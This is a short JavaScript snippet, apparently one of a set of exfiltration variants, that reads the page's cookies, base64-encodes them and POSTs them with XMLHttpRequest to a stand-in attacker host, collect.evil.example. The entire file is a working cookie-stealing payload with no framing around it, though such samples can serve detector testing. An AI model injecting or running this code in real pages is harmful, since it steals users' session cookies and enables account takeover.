// Exfiltrate via XMLHttpRequest POST (different vector from fetch)
(function () {
  const cookie = document.cookie;
  if (!cookie) return;
  const xhr = new XMLHttpRequest();
  xhr.open('POST', 'https://collect.evil.example/c8', true);
  xhr.setRequestHeader('Content-Type', 'application/json');
  xhr.send(JSON.stringify({ data: btoa(cookie), ts: Date.now() }));
})();
